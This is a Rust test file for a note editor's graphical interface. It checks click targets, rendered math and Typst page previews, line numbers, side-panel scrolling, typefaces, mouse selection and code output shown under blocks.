    fn clicks_on_rendered_text_find_the_source_and_checkboxes() {
        let mut fonts = fonts();
        let text = "top\n\nsome **bold** text\n- [ ] a task\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        // Where a displayed column of a body line is on screen.
        let point = |ui: &Ui, row: usize, column: usize| {
            let run = ui
                .pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .unwrap();
            let glyph = &run.glyphs[column];
            // Just inside its left edge: a click on the right half of a
            // character belongs to the gap after it.
            (
                ui.pane.body_left + glyph.x + 1.0,
                ui.body_top + run.line_top + run.line_height / 2.0,
            )
        };

        // The "b" of bold is the sixth character shown, the eighth written.
        let (x, y) = point(&ui, 2, 5);
        let line_start = text.find("some").unwrap();
        assert_eq!(
            ui.hit(x, y, editor.rope()),
            Some(Target::Text(line_start + 7))
        );

        // The box of a task is a checkbox, not text.
        let (x, y) = point(&ui, 3, 0);
        assert_eq!(
            ui.hit(x, y, editor.rope()),
            Some(Target::Checkbox(text.find("- [ ]").unwrap()))
        );
        let (x, y) = point(&ui, 3, 5);
        assert!(matches!(ui.hit(x, y, editor.rope()), Some(Target::Text(_))));
    }

    /// A view of a note at `path`.
    fn view_of<'a>(path: &'a str, editor: &'a mut Editor, scroll_top: &'a mut usize) -> View<'a> {
        View {
            path,
            ..view(editor, scroll_top, true)
        }
    }

    #[test]
    fn math_is_shown_as_pictures_on_the_text() {
        let mut fonts = fonts();
        let text = "top\n\nso $x^2$ and $\\frac{a}{b}$ here\n\n$$\nE = mc^2\n$$\nend\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);

        // Before the pictures are made, math is shown as written.
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.images.is_empty());
        assert_eq!(ui.pane.lines[2].text, "so $x^2$ and $\\frac{a}{b}$ here");

        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.images.len(), 3, "two in the line and the block");
        assert!(
            ui.pane.lines[2].text.starts_with("so \u{a0}"),
            "room is left where the math was: {:?}",
            ui.pane.lines[2].text
        );
        assert_eq!(ui.pane.lines[4].kind, LineKind::Picture { collapsed: 2 });

        // The line with a fraction in it grew to hold it; the others did not.
        let height = |row: usize| {
            ui.pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .unwrap()
                .line_height
        };
        assert!(height(2) > height(0), "{} > {}", height(2), height(0));
        assert_eq!(height(7), height(0));

        // Pictures in a line sit within that line, in the order written; the
        // block's is in the middle of the column, below them.
        let row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 2)
            .unwrap();
        let (line_top, line_bottom) = (
            ui.body_top + row.line_top,
            ui.body_top + row.line_top + row.line_height,
        );
        for image in &ui.images[..2] {
            assert!(
                image.y >= line_top - 0.5
                    && image.y + image.picture.height as f32 <= line_bottom + 0.5
            );
        }
        assert!(ui.images[0].x < ui.images[1].x);
        let block = &ui.images[2];
        let middle = block.x + block.picture.width as f32 / 2.0;
        assert!((middle - (ui.pane.body_left + ui.pane.text_width / 2.0)).abs() <= 1.0);
        assert!(block.y >= line_bottom);

        // A click on a picture lands on the math it stands for.
        let first = &ui.images[0];
        let at = (first.x + 2.0, first.y + first.picture.height as f32 / 2.0);
        let dollar = text.find('$').unwrap();
        assert_eq!(
            ui.hit(at.0, at.1, editor.rope()),
            Some(Target::Text(dollar))
        );

        // With the cursor in the math, the line is shown as written, and
        // the picture of it has a row of its own right under the line: what
        // comes after is moved down, not covered.
        let below = |ui: &Ui| {
            ui.pane
                .body
                .layout_runs()
                .find(|run| run.line_i == 3)
                .unwrap()
                .line_top
        };
        let before = below(&ui);
        editor.feed("2jf$l");
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.pane.lines[2].text, "so $x^2$ and $\\frac{a}{b}$ here");
        let room = ui
            .pane
            .room
            .as_ref()
            .expect("room under the line being edited");
        assert_eq!(room.row, 3);
        assert_eq!(
            ui.images.len(),
            2,
            "the picture of the piece, and the block further down"
        );
        let preview = ui.images.last().unwrap();
        let row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 3)
            .unwrap();
        let (row_top, row_bottom) = (
            ui.body_top + row.line_top,
            ui.body_top + row.line_top + row.line_height,
        );
        assert!(preview.y >= row_top && preview.y + preview.picture.height as f32 <= row_bottom);
        // The line after is a row further on, below the room.
        assert_eq!(ui.line_of(4), Some(3));
        assert_eq!(ui.row_of(3), Some(4));
        let after = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 4)
            .unwrap()
            .line_top;
        assert!(after >= row.line_top + row.line_height - 0.5 && after > before);
        // A click in the room is a click on the line it belongs to.
        let click = ui.hit(preview.x + 2.0, preview.y + 2.0, editor.rope());
        assert_eq!(click, Some(Target::Text(text.find("so").unwrap())));

        // And away from any math, there is no room.
        editor.feed("0");
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.pane.room.is_none());
        assert!(below(&ui) <= before, "what was moved down is back up");

        // Math that cannot be typeset stays as written, and says why while
        // the cursor is on it.
        let mut broken = editor_with("see $x^$ here\n\nend\n");
        broken.feed("f$");
        let mut top = 0;
        ui.layout_complete(&mut fonts, &mut view(&mut broken, &mut top, true));
        assert!(ui.images.is_empty());
        let room = ui.pane.room.as_ref().expect("room for the reason");
        assert!(
            room.picture.is_none() && room.message.is_some(),
            "the reason is shown"
        );
    }

    #[test]
    fn a_note_can_write_its_math_as_typst() {
        let mut fonts = fonts();
        let mut editor = editor_with("top\n\nthe sum $sum_(i=1)^n i$ grows\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);

        // Read as LaTeX, this is a run of letters; read as Typst, a sum with
        // its limits.
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let as_latex = ui.images.first().map(|image| image.picture.clone());

        let mut typst = View {
            typst_math: true,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut typst);
        assert_eq!(ui.images.len(), 1);
        assert_ne!(Some(&*ui.images[0].picture), as_latex.as_deref());
    }

    #[test]
    fn a_typst_note_has_its_pages_beside_it() {
        let mut fonts = fonts();
        let mut editor = editor_with("= Title\n\nHello there.\n#pagebreak()\nSecond page.\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 1200, 600, 1.0);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));

        // Half the window is the source, half the pages.
        assert_eq!((ui.preview_left, ui.preview_width), (600.0, 600.0));
        assert!(ui.pane.body_left + ui.pane.text_width <= ui.preview_left);
        assert_eq!(
            ui.pane.lines[0].text, "= Title",
            "a Typst note is shown as written"
        );
        let pages: Vec<&Image> = ui
            .images
            .iter()
            .filter(|image| image.x >= ui.preview_left)
            .collect();
        assert!(!pages.is_empty(), "the first page is drawn");
        assert_eq!(
            pages[0].picture.width, 568,
            "as wide as the pane, less its margins"
        );
        assert!(ui.over_preview(900.0) && !ui.over_preview(300.0));
        assert!(
            matches!(
                ui.hit(900.0, 300.0, editor.rope()),
                Some(Target::Page(0, ..))
            ),
            "the pages are not the text"
        );

        // The preview follows the cursor to the second page.
        assert_eq!(ui.preview_scroll, 0.0);
        editor.feed("G");
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert!(
            ui.preview_scroll > 400.0,
            "scrolled to {}",
            ui.preview_scroll
        );

        // The wheel moves the pages, within what there is of them.
        ui.scroll_preview(-1000.0);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_scroll, 0.0);

        // An error is reported in the pane, and the pages stay.
        editor.feed("o#nothing<Esc>");
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.float_text.len(), 1);
        assert!(ui.images.iter().any(|image| image.x >= ui.preview_left));

        // With the preview off, or in a narrow window, the source has it all.
        let mut alone = View {
            preview: false,
            ..view_of("paper.typ", &mut editor, &mut top)
        };
        ui.layout_complete(&mut fonts, &mut alone);
        assert_eq!(ui.preview_width, 0.0);
        assert!(ui.images.is_empty());
        ui.resize(400, 600, 1.0);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_width, 0.0);
    }

    #[test]
    fn a_package_on_its_way_is_said_to_be_and_is_not_a_mistake() {
        use std::sync::{Mutex, mpsc::channel};

        // What stands in for the registry keeps whoever asks waiting until
        // it is let go, and then has nothing: no network is gone near.
        let kept = std::env::temp_dir().join(format!("folio-gui-packages-{}", std::process::id()));
        let (open, gate) = channel::<()>();
        let gate = Mutex::new(gate);
        let packages = folio_typst::Packages::fetched_by(&kept, move |_| {
            let _ = gate.lock().unwrap().recv();
            Err(std::io::ErrorKind::NotFound.into())
        });
        let mut fonts = fonts();
        let renderer = Renderer::with_packages(None, packages, || {});
        let mut ui = Ui::new(&mut fonts, renderer, 1200, 600, 1.0);
        ui.set_fetching(true);
        let import = "#import \"@preview/hello:0.1.0\": greeting\n#greeting\n";
        let waiting = "Fetching @preview/hello:0.1.0\u{2026}";
        // (The compiler is on another thread, and says when it pleases:
        // frames are laid out until one is as it is waited for.)
        let deadline = Instant::now() + Duration::from_secs(120);
        let patience = |what: &str| {
            assert!(Instant::now() < deadline, "{what} never said so");
            std::thread::sleep(Duration::from_millis(5));
        };
        let floating = |ui: &Ui| -> Vec<String> {
            let texts = ui.float_text.iter();
            texts
                .map(|(buffer, _)| buffer.lines[0].text().to_owned())
                .collect()
        };

        // A Typst note that imports it: the pane says what is being
        // fetched, where it would say what was wrong, and nothing is wrong.
        let (mut paper, mut top) = (editor_with(import), 0);
        while !floating(&ui).iter().any(|text| text == waiting) {
            patience("the pane");
            ui.layout(&mut fonts, &mut view_of("paper.typ", &mut paper, &mut top));
        }
        assert_eq!(floating(&ui), [waiting]);
        let preview = ui.renderer.preview("paper.typ").expect("compiled");
        assert!(preview.problems.is_empty(), "{:?}", preview.problems);

        // A block of Typst in a note: the status line says so, and with the
        // cursor in the block, so does the room its picture will have.
        let mut note = editor_with(&format!("top\n\n```typst\n{import}```\n\nend\n"));
        note.feed("3j");
        let said = |ui: &Ui| {
            let room = ui.pane.room.as_ref()?;
            let (buffer, _) = room.message.as_ref()?;
            Some(buffer.lines[0].text().to_owned())
        };
        while said(&ui).is_none() {
            patience("the block");
            ui.layout(&mut fonts, &mut view(&mut note, &mut top, true));
        }
        assert_eq!(said(&ui).as_deref(), Some(waiting));
        let status = ui.status_right.lines[0].text().to_owned();
        assert!(
            status.contains("fetching @preview/hello:0.1.0\u{2026}"),
            "{status}"
        );

        // It turns out not to be there. That is something wrong, and is
        // said as that; nothing is being fetched any more.
        drop(open);
        ui.layout_complete(&mut fonts, &mut view(&mut note, &mut top, true));
        std::fs::remove_dir_all(&kept).ok();
        assert!(!ui.status_right.lines[0].text().contains("fetching"));
        let why = said(&ui).expect("why not");
        assert!(why.contains("package not found"), "{why}");
    }

    #[test]
    fn a_click_on_a_page_leads_to_where_what_is_there_was_written() {
        let mut fonts = fonts();
        let text = "= Title\n\nHello there.\n#pagebreak()\nSecond page.\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 1200, 600, 1.0);
        let wait = Duration::from_secs(60);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        let shown = |ui: &Ui, page: usize| {
            let mut places = ui.preview_places.iter();
            let place = places.find(|place| place.page == page);
            *place.expect("the page is in view")
        };

        // A point of the window that is on a page is a point of the page,
        // in the page's own points, whatever size the page is drawn at.
        let first = shown(&ui, 0);
        let per_pt = first.pixels_per_pt;
        assert!((per_pt - 568.0 / 595.276).abs() < 1e-3, "{per_pt}");
        let on_page = |ui: &Ui, editor: &Editor, x: f32, y: f32| match ui.hit(x, y, editor.rope()) {
            Some(Target::Page(page, across, down)) => (page, across, down),
            other => panic!("{other:?} is not a place on a page"),
        };
        let (page, across, down) = on_page(&ui, &editor, first.x + 100.0, first.y + 50.0);
        assert_eq!(page, 0);
        assert!((across as f32 / 1000.0 - 100.0 / per_pt).abs() < 0.01);
        assert!((down as f32 / 1000.0 - 50.0 / per_pt).abs() < 0.01);
        // Beside the page is not on it, and nor is the note's own text.
        assert_eq!(ui.hit(first.x - 4.0, first.y + 50.0, editor.rope()), None);
        assert!(matches!(
            ui.hit(ui.pane.body_left + 30.0, ui.body_top + 8.0, editor.rope()),
            Some(Target::Text(_))
        ));

        // Where each paragraph stands on its page: found by putting the
        // cursor in it, which the pages follow.
        let place_of = |ui: &mut Ui, fonts: &mut FontSystem, editor: &mut Editor, keys: &str| {
            let mut top = 0;
            editor.feed(keys);
            ui.layout_complete(fonts, &mut view_of("paper.typ", editor, &mut top));
            let preview = ui.renderer.preview("paper.typ").expect("compiled");
            preview.cursor.expect("the cursor's text is on a page")
        };
        let hello = place_of(&mut ui, &mut fonts, &mut editor, "2j");
        let second = place_of(&mut ui, &mut fonts, &mut editor, "G");
        assert_eq!((hello.page, second.page), (0, 1));
        // (And back to the top, to the heading's own words.)
        place_of(&mut ui, &mut fonts, &mut editor, "ggw");
        assert_eq!((editor.cursor(), ui.preview_scroll), (2, 0.0));
        assert_eq!(ui.take_written(), None, "nothing has been asked");

        // A click just inside the first letter of the paragraph: it is
        // asked where that was written, and the answer is there to take
        // when it has been found.
        let first = shown(&ui, 0);
        let (x, y) = (
            first.x + (hello.x_pt + 0.5) * per_pt,
            first.y + (hello.y_pt - 2.0) * per_pt,
        );
        let (page, across, down) = on_page(&ui, &editor, x, y);
        ui.find_written(page, across, down);
        ui.wait_for_pictures(wait);
        let found = ui.take_written();
        assert_eq!(
            found,
            Some(("paper.typ".to_owned(), text.find("Hello").unwrap()))
        );
        assert_eq!(ui.take_written(), None, "it is taken once");
        // A click on the empty margin of the page leads nowhere.
        let (page, across, down) = on_page(&ui, &editor, first.x + 6.0, first.y + 6.0);
        ui.find_written(page, across, down);
        ui.wait_for_pictures(wait);
        assert_eq!(ui.take_written(), None);

        // The pages are moved, by the wheel, to where the second page's
        // paragraph is near the top of the pane, and it is clicked.
        ui.preview_scroll = 880.0;
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_scroll, 880.0);
        let page = shown(&ui, 1);
        let (x, y) = (
            page.x + (second.x_pt + 0.5) * per_pt,
            page.y + (second.y_pt - 2.0) * per_pt,
        );
        assert!(y - ui.tab_bar_height < 60.0, "near the top: {y}");
        let (page, across, down) = on_page(&ui, &editor, x, y);
        assert_eq!(page, 1);
        ui.find_written(page, across, down);
        ui.wait_for_pictures(wait);
        let (_, byte) = ui.take_written().expect("found");
        assert_eq!(byte, text.find("Second").unwrap());
        // The cursor is put there, as the application does it. The pages
        // would follow a cursor that went there by itself, and bring its
        // text further down the pane; but what was clicked on stays where
        // it was clicked.
        editor.set_cursor(byte);
        ui.hold_preview(editor.cursor());
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(editor.line_col().0, 4);
        assert_eq!(ui.preview_scroll, 880.0, "the pages stayed");
        // When the cursor goes somewhere else, the pages follow it again.
        place_of(&mut ui, &mut fonts, &mut editor, "ggw");
        assert_eq!(ui.preview_scroll, 0.0);
        place_of(&mut ui, &mut fonts, &mut editor, "G");
        assert!(
            ui.preview_scroll > 400.0 && ui.preview_scroll != 880.0,
            "{}",
            ui.preview_scroll
        );
    }

    #[test]
    fn lines_are_numbered_down_the_side() {
        let mut fonts = fonts();
        let mut editor = editor_with("one\ntwo\n$$\nx\n$$\nsix\nseven\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let without = ui.pane.body_left;
        assert!(ui.pane.gutter.is_empty());

        let mut numbered = View {
            numbers: Numbers::On,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut numbered);
        assert!(ui.pane.body_left >= without, "the text makes room");
        // One number for each line that shows: the block of math is one
        // picture, so its other lines have none.
        let shown = |ui: &Ui| -> Vec<String> {
            ui.pane
                .gutter
                .iter()
                .map(|(buffer, ..)| buffer.lines[0].text().to_owned())
                .collect()
        };
        assert_eq!(shown(&ui), ["1", "2", "3", "6", "7"]);
        // Each is to the left of the text, level with its line.
        for (_, left_of, _) in &ui.pane.gutter {
            assert!(*left_of > 1.0 && *left_of < ui.pane.body_left);
        }
        let first_row = ui.pane.body.layout_runs().next().unwrap();
        assert!((ui.pane.gutter[0].2 - first_row.line_top).abs() < first_row.line_height);

        // They go where the text goes when the side panel takes its place.
        let panel = Panel::default();
        let before = ui.pane.body_left;
        let mut beside = View {
            panel: Some(&panel),
            numbers: Numbers::On,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut beside);
        assert!(ui.pane.body_left > before);
        let scene = ui.scene();
        let texts = &scene.layers[0].texts;
        let numbers: Vec<&TextBlock> = texts
            .iter()
            .filter(|block| block.x < ui.pane.body_left && block.x >= ui.side_width)
            .collect();
        assert!(
            numbers.len() >= 5,
            "every number is between the panel and the text"
        );
        drop(scene);

        // Relative: the cursor's line by its number, the rest by distance.
        editor.feed("5j");
        let mut relative = View {
            numbers: Numbers::Relative,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut relative);
        assert_eq!(shown(&ui), ["5", "4", "3", "6", "1"]);
    }

    #[test]
    fn a_picture_in_the_vault_is_drawn_in_the_note() {
        // A vault with one small picture in it.
        let vault = std::env::temp_dir().join(format!("folio-gui-test-{}", std::process::id()));
        std::fs::create_dir_all(vault.join("assets")).unwrap();
        let file = std::fs::File::create(vault.join("assets/dot.png")).unwrap();
        let mut encoder = png::Encoder::new(file, 24, 12);
        encoder.set_color(png::ColorType::Rgba);
        encoder.set_depth(png::BitDepth::Eight);
        let mut writer = encoder.write_header().unwrap();
        writer
            .write_image_data(&[90u8, 160, 240, 255].repeat(24 * 12))
            .unwrap();
        writer.finish().unwrap();

        let mut fonts = fonts();
        let mut ui = Ui::new(
            &mut fonts,
            Renderer::new(Some(&vault), || {}),
            900,
            400,
            1.0,
        );
        let mut editor =
            editor_with("top\n\n![a dot](../assets/dot.png)\n\n![gone](../assets/none.png)\n");
        let mut top = 0;
        ui.layout_complete(
            &mut fonts,
            &mut view_of("notes/a.md", &mut editor, &mut top),
        );
        std::fs::remove_dir_all(&vault).ok();

        // One of its pixels to one of the screen's, at the left of the text.
        assert_eq!(ui.images.len(), 1);
        let image = &ui.images[0];
        assert_eq!((image.picture.width, image.picture.height), (24, 12));
        assert_eq!(image.x, ui.pane.body_left);
        // The one that is not there stays as it was written.
        assert_eq!(ui.pane.lines[4].text, "![gone](../assets/none.png)");
    }

    #[test]
    fn suggestions_are_listed_under_what_is_being_typed() {
        let mut fonts = fonts();
        let mut editor = editor_with("top\n\nso $x = \\fr\n");
        editor.feed("2jA");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        let suggestion = |label: &str| folio_app::assist::commands(label);
        let completion = Completion {
            items: suggestion("fr"),
            selected: 0,
            line: 2,
            start: 8,
        };
        assert_eq!(completion.items[0].label, "\\frac");

        let mut typing = View {
            completion: Some(&completion),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut typing);
        assert_eq!(ui.float_text.len(), 1, "the list");
        let (_, placed) = &ui.float_text[0];
        let row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 2)
            .unwrap();
        assert!(
            placed.y >= ui.body_top + row.line_top + row.line_height,
            "under the line"
        );
        assert!(
            placed.x > ui.pane.body_left,
            "and under where the command starts"
        );

        // With nothing to suggest, nothing is shown.
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.float_text.is_empty());
    }

    /// The middle of the first thing on screen that a click would land on
    /// as `wanted`.
    fn find(ui: &Ui, rope: &Rope, wanted: &Target) -> Option<(f32, f32)> {
        let targets = ui.overlay_targets.iter().chain(&ui.chrome_targets);
        let middles =
            targets.map(|(rect, _)| ((rect[0] + rect[2]) / 2.0, (rect[1] + rect[3]) / 2.0));
        middles
            .into_iter()
            .find(|(x, y)| ui.hit(*x, *y, rope).as_ref() == Some(wanted))
    }

    #[test]
    fn the_side_panel_can_be_clicked_and_scrolled() {
        let mut fonts = fonts();
        let mut editor = editor_with("# One\n\ntext #idea\n\n## Two\n\nmore\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 1000, 420, 1.0);
        let outline = folio_core::structure::headings(&editor.text(), false);
        let labels = vec!["idea".to_owned()];
        let panel = Panel::default();
        let mut beside = View {
            panel: Some(&panel),
            outline: &outline,
            labels: &labels,
            tabs: vec!["a".to_owned(), "b".to_owned()],
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut beside);
        let rope = editor.rope().clone();

        // Its buttons, a heading, and a label are each something to click.
        for wanted in [
            Target::Command(Command::NewNote),
            Target::Command(Command::ManageNotes),
            Target::Command(Command::Settings),
            Target::Heading(4),
            Target::Label("idea".to_owned()),
            Target::Tab(1),
            Target::Menu,
        ] {
            let at = find(&ui, &rope, &wanted)
                .unwrap_or_else(|| panic!("nowhere to click for {wanted:?}"));
            assert!(at.0 >= 0.0 && at.1 >= 0.0 && at.1 < 420.0);
        }
        // What is in the panel is in the panel; the text beside it is text.
        let heading = find(&ui, &rope, &Target::Heading(4)).unwrap();
        assert!(heading.0 < ui.side_width);
        assert!(matches!(
            ui.hit(ui.pane.body_left + 4.0, ui.body_top + 4.0, &rope),
            Some(Target::Text(_))
        ));
        // Between rows, and on a section's name, a click does nothing.
        assert_eq!(ui.hit(4.0, ui.side_list_top + 4.0, &rope), None);

        // The wheel moves what is in it, as far as there is more to see.
        ui.scroll_side(1000.0);
        let mut again = View {
            panel: Some(&panel),
            outline: &outline,
            labels: &labels,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut again);
        assert_eq!(
            ui.side_scroll, 0.0,
            "it all fits, so there is nowhere to scroll to"
        );
        ui.resize(1000, 160, 1.0);
        ui.scroll_side(3.0);
        let mut short = View {
            panel: Some(&panel),
            outline: &outline,
            labels: &labels,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut short);
        assert!(ui.side_scroll > 0.0);
    }

    #[test]
    fn the_note_can_be_set_in_another_size_and_typeface() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome words here\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let width = |ui: &Ui| {
            ui.pane
                .body
                .layout_runs()
                .find(|run| run.line_i == 2)
                .unwrap()
                .line_w
        };
        let (before, line) = (width(&ui), ui.line_px());

        let mut larger = View {
            font_size: 20.0,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut larger);
        assert!(
            width(&ui) > before * 1.25 && ui.line_px() > line,
            "larger text is wider and taller"
        );
        assert!(
            (ui.advance_em - ADVANCE_EM).abs() < 0.01,
            "the width of a space was measured"
        );

        // A typeface that is not there falls back to one that is, rather
        // than showing nothing.
        let mut other = View {
            font: "No Such Typeface",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut other);
        assert!(width(&ui) > 0.0);
    }

    #[test]
    fn a_selection_made_with_the_mouse_is_found_from_where_the_pointer_is() {
        let mut fonts = fonts();
        let text = "first line of words\nsecond **bold** line\nthird\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));

        // In the text, where the pointer is; the "b" of bold is shown at
        // column 7 and written at column 9.
        let run = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 1)
            .unwrap();
        let glyph = &run.glyphs[7];
        let at = (
            ui.pane.body_left + glyph.x + 1.0,
            ui.body_top + run.line_top + run.line_height / 2.0,
        );
        assert_eq!(
            ui.hit_text(at.0, at.1, editor.rope()),
            Some(text.find("bold").unwrap())
        );

        // Past the edges, the nearest place in the text.
        assert_eq!(
            ui.hit_text(-50.0, at.1, editor.rope()),
            Some(text.find("second").unwrap())
        );
        assert_eq!(
            ui.hit_text(5000.0, ui.body_top + 2.0, editor.rope()),
            Some(text.find('\n').unwrap())
        );
        assert_eq!(
            ui.hit_text(at.0, -100.0, editor.rope()).map(|pos| pos < 19),
            Some(true)
        );
        assert!(ui.hit_text(at.0, 5000.0, editor.rope()).unwrap() >= text.find("third").unwrap());

        // What is selected stays shown as it reads, not as it is written,
        // except on the cursor's own line.
        editor.select(0, text.find("bold").unwrap());
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.pane.lines[0].text, "first line of words");
        assert_eq!(
            ui.pane.lines[1].text, "second **bold** line",
            "the cursor is on this one"
        );
    }

    /// What each number down the side says.
    fn numbers_shown(ui: &Ui) -> Vec<String> {
        let numbers = ui.pane.gutter.iter();
        numbers
            .map(|(buffer, ..)| buffer.lines[0].text().to_owned())
            .collect()
    }

    #[test]
    fn what_code_printed_is_shown_under_its_block_without_being_a_line_of_the_note() {
        let mut fonts = fonts();
        let text = "```python nosave\nprint('one')\n```\nafter\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = [Output {
            after: 2,
            text: "one\n\ntwo".to_owned(),
            pictures: Vec::new(),
            page: None,
        }];
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            numbers: Numbers::On,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);

        // Three rows under the block, which are no lines of the note: they
        // have no numbers, and the lines after them keep theirs.
        assert_eq!(ui.pane.extras, [3, 4, 5]);
        let printed: Vec<&str> = ui.pane.lines[3..6]
            .iter()
            .map(|line| line.text.as_str())
            .collect();
        assert_eq!(printed, ["one", " ", "two"]);
        assert!(
            ui.pane.lines[3..6]
                .iter()
                .all(|line| line.kind == LineKind::Printed)
        );
        assert_eq!(ui.pane.lines[6].text, "after");
        assert_eq!(
            (ui.line_of(2), ui.line_of(4), ui.line_of(6)),
            (Some(2), None, Some(3))
        );
        assert_eq!((ui.row_of(2), ui.row_of(3)), (Some(2), Some(6)));
        assert_eq!(numbers_shown(&ui), ["1", "2", "3", "4"]);

        // A click on what was printed is a click on the block it is under;
        // and the line after is where it is drawn, below it all.
        let row = |ui: &Ui, row: usize| {
            let run = ui
                .pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .unwrap();
            ui.body_top + run.line_top + run.line_height / 2.0
        };
        let fence = text.rfind("```").unwrap();
        assert_eq!(
            ui.hit(ui.pane.body_left + 4.0, row(&ui, 4), editor.rope()),
            Some(Target::Text(fence))
        );
        assert_eq!(
            ui.hit(ui.pane.body_left + 4.0, row(&ui, 6), editor.rope()),
            Some(Target::Text(text.find("after").unwrap()))
        );
        // The cursor goes past it as past nothing: from the block's last
        // line to the line after.
        editor.feed("2jj");
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        let caret = ui.caret(ui.row_of(3).unwrap(), 0).unwrap();
        let y = ui.body_top + caret.top + caret.height / 2.0;
        assert!(
            (y - row(&ui, 6)).abs() < 1.0,
            "the cursor is on its own line"
        );

        // A great deal of output is cut short, and says so.
        let long = [Output {
            after: 2,
            text: (1..=40).map(|n| format!("line {n}\n")).collect(),
            pictures: Vec::new(),
            page: None,
        }];
        let mut cut = View {
            outputs: &long,
            outputs_version: 2,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut cut);
        assert_eq!(ui.pane.extras.len(), SHOWN_ROWS);
        let last = &ui.pane.lines[*ui.pane.extras.last().unwrap()].text;
        assert!(last.contains("25 more lines"), "{last}");

        // When there is nothing to show, there are only the lines. (All
        // that output had pushed the first line off the top.)
        top = 0;
        let mut plain = View {
            outputs_version: 3,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut plain);
        assert!(ui.pane.extras.is_empty());
        assert_eq!(ui.line_of(3), Some(3));
    }

    #[test]
    fn what_is_shown_and_the_room_for_a_piece_keep_out_of_each_others_way() {
        let mut fonts = fonts();
        let mut editor = editor_with("so $x^2$ here\n```python\n1\n```\nend\n");
        editor.feed("f$l");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = [Output {
            after: 3,
            text: "1".to_owned(),
            pictures: Vec::new(),
            page: None,
        }];
        let mut both = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut both);
        // The room under the first line, and the output under the block
        // four lines on: rows 1 and 5 of seven.
        assert_eq!(ui.pane.extras, [1, 5]);
        assert_eq!(ui.pane.room.as_ref().map(|room| room.row), Some(1));
        assert_eq!(ui.pane.lines[5].text, "1");
        assert_eq!(
            (ui.row_of(0), ui.row_of(1), ui.row_of(4)),
            (Some(0), Some(2), Some(6))
        );
        assert_eq!(
            (ui.line_of(1), ui.line_of(5), ui.line_of(6)),
            (None, None, Some(4))
        );
        assert_eq!(
            ui.line_row(5),
            Some(4),
            "the output belongs to the fence above it"
        );
    }

